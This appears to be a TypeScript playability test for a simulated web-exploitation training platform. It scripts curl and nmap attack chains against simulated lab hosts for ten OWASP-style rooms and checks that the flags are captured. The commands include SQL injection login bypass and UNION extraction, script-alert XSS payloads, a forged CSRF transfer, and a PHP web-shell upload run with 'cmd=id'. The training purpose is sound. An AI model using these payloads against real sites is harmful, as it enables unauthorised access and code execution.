// ============================================================================
// BATCH 2 — WEB EXPLOITATION (OWASP TOP 10) PLAYABILITY TEST
// Loads each real Batch-2 SDK room, starts it in the engine, plays the
// intended attack chain, and asserts every objective completes and every flag
// is auto-captured at full score.
// ============================================================================

import { describe, it, before } from 'node:test';
import assert from 'node:assert/strict';
import { join } from 'node:path';
import { SimulationEngine } from '../src/engine/SimulationEngine.js';
import { RoomEngine } from '../src/room-engine/RoomEngine.js';
import { RoomLoader } from '../src/room-sdk/index.js';
import { NmapTool } from '../src/tools/builtin/nmap/NmapTool.js';
import { CurlTool } from '../src/tools/builtin/curl/CurlTool.js';

const ROOMS_DIR = join(import.meta.dirname, '../../../rooms/web');

interface BatchRoom {
  slug: string;
  commands: string[];
  expectedFlags: string[];
}

const ROOMS: BatchRoom[] = [
  {
    slug: 'http-requests-responses',
    commands: [
      'curl http://10.10.20.10/',
      'curl -i http://10.10.20.10/',
      'curl http://10.10.20.10/crash',
      'curl -X POST -d "note=hello" http://10.10.20.10/notes',
      'curl -H "X-Debug: on" http://10.10.20.10/debug',
    ],
    expectedFlags: ['flag-http', 'flag-http-debug'],
  },
  {
    slug: 'cookies-and-sessions',
    commands: [
      'curl http://10.10.20.11/',
      'curl -X POST -d "username=admin&password=s3cur3_4dm1n_pw" http://10.10.20.11/login',
      'curl -b "session=sess_admin" http://10.10.20.11/profile',
      'curl -b "session=sess_admin" http://10.10.20.11/admin',
    ],
    expectedFlags: ['flag-session'],
  },
  {
    slug: 'authentication-and-authorization',
    commands: [
      'curl -X POST -d "username=admin&password=s3cur3_4dm1n_pw" http://10.10.20.12/login',
      'curl http://10.10.20.12/profile?id=1',
      'curl -b "session=sess_admin" http://10.10.20.12/admin',
    ],
    expectedFlags: ['flag-idor', 'flag-admin'],
  },
  {
    slug: 'sql-injection-basics',
    commands: [
      'nmap -sV 10.10.20.13',
      'curl http://10.10.20.13/',
      "curl -X POST -d \"username=' OR 1=1 --&password=x\" http://10.10.20.13/login",
    ],
    expectedFlags: ['flag-sqli'],
  },
  {
    slug: 'sql-injection-advanced',
    commands: [
      'curl http://10.10.20.14/products?id=1',
      'curl http://10.10.20.14/products?id=1 ORDER BY 1',
      'curl "http://10.10.20.14/products?id=1%20UNION%20SELECT%201,title,flag_value%20FROM%20page_flags--%20"',
    ],
    expectedFlags: ['flag-union'],
  },
  {
    slug: 'xss-reflected',
    commands: [
      'curl http://10.10.20.15/search?q=test',
      'curl "http://10.10.20.15/search?q=<script>alert(1)</script>"',
    ],
    expectedFlags: ['flag-xss-refl'],
  },
  {
    slug: 'xss-stored',
    commands: [
      'curl http://10.10.20.16/guestbook',
      'curl -X POST -d "author=attacker&message=<script>alert(1)</script>" http://10.10.20.16/guestbook',
      'curl http://10.10.20.16/admin',
    ],
    expectedFlags: ['flag-xss-stored'],
  },
  {
    slug: 'csrf',
    commands: [
      'curl http://10.10.20.17/',
      'curl -X POST -b "session=victim-abc123" -d "to=attacker&amount=1000" http://10.10.20.17/transfer',
    ],
    expectedFlags: ['flag-csrf'],
  },
  {
    slug: 'file-upload-vulnerabilities',
    commands: [
      'curl -X POST -d "filename=shell.php&content=<?php echo owned;?>" http://10.10.20.18/upload',
      'curl "http://10.10.20.18/uploads/shell.php?cmd=id"',
    ],
    expectedFlags: ['flag-upload'],
  },
  {
    slug: 'web-exploitation-lab',
    commands: [
      "curl -X POST -d \"username=' OR 1=1--&password=x\" http://10.10.20.19/login",
      'curl -b "session=sess_admin" http://10.10.20.19/admin',
      'curl -X POST -b "session=sess_admin" -d "filename=shell.php&content=<?php echo owned;?>" http://10.10.20.19/upload',
      'curl -b "session=sess_admin" "http://10.10.20.19/uploads/shell.php?cmd=id"',
    ],
    expectedFlags: ['flag-final-admin', 'flag-final-rce'],
  },
];

describe('Batch 2 — Web Exploitation rooms (playability)', () => {
  let loader: RoomLoader;

  before(() => {
    loader = new RoomLoader(ROOMS_DIR);
  });

  for (const room of ROOMS) {
    it(`${room.slug} completes all objectives at full score and captures flags`, async () => {
      const bundle = loader.loadRoom(room.slug);
      const def = loader.toRoomDefinition(bundle);
      const engine = new SimulationEngine();
      const roomEngine = new RoomEngine(engine);
      await engine.registerPlugin(new NmapTool());
      await engine.registerPlugin(new CurlTool());
      roomEngine.loadRoom(def);
      const started = roomEngine.startRoom(def.id, 'batch2-tester');
      const session = started.session;
      const sid = session.getId();

      for (const cmd of room.commands) {
        const result = await session.executeCommand(cmd);
        assert.equal(result.success, true, `${room.slug}: '${cmd}' should succeed: ${result.output}`);
        roomEngine.checkTaskCompletion(sid, cmd);
      }

      const active = roomEngine.getActiveRoom(sid);
      assert.equal(
        active!.completedTasks.length,
        def.tasks.length,
        `${room.slug}: all ${def.tasks.length} objectives should complete`
      );
      assert.equal(
        active!.totalScore,
        bundle.metadata.points,
        `${room.slug}: full score of ${bundle.metadata.points}`
      );

      const captured = session.getMachine().getCapturedFlags().map((f: any) => f.id ?? f.flagId ?? f.name);
      for (const flagId of room.expectedFlags) {
        assert.ok(captured.includes(flagId), `${room.slug}: flag '${flagId}' should be captured (got ${captured})`);
      }
    });
  }
});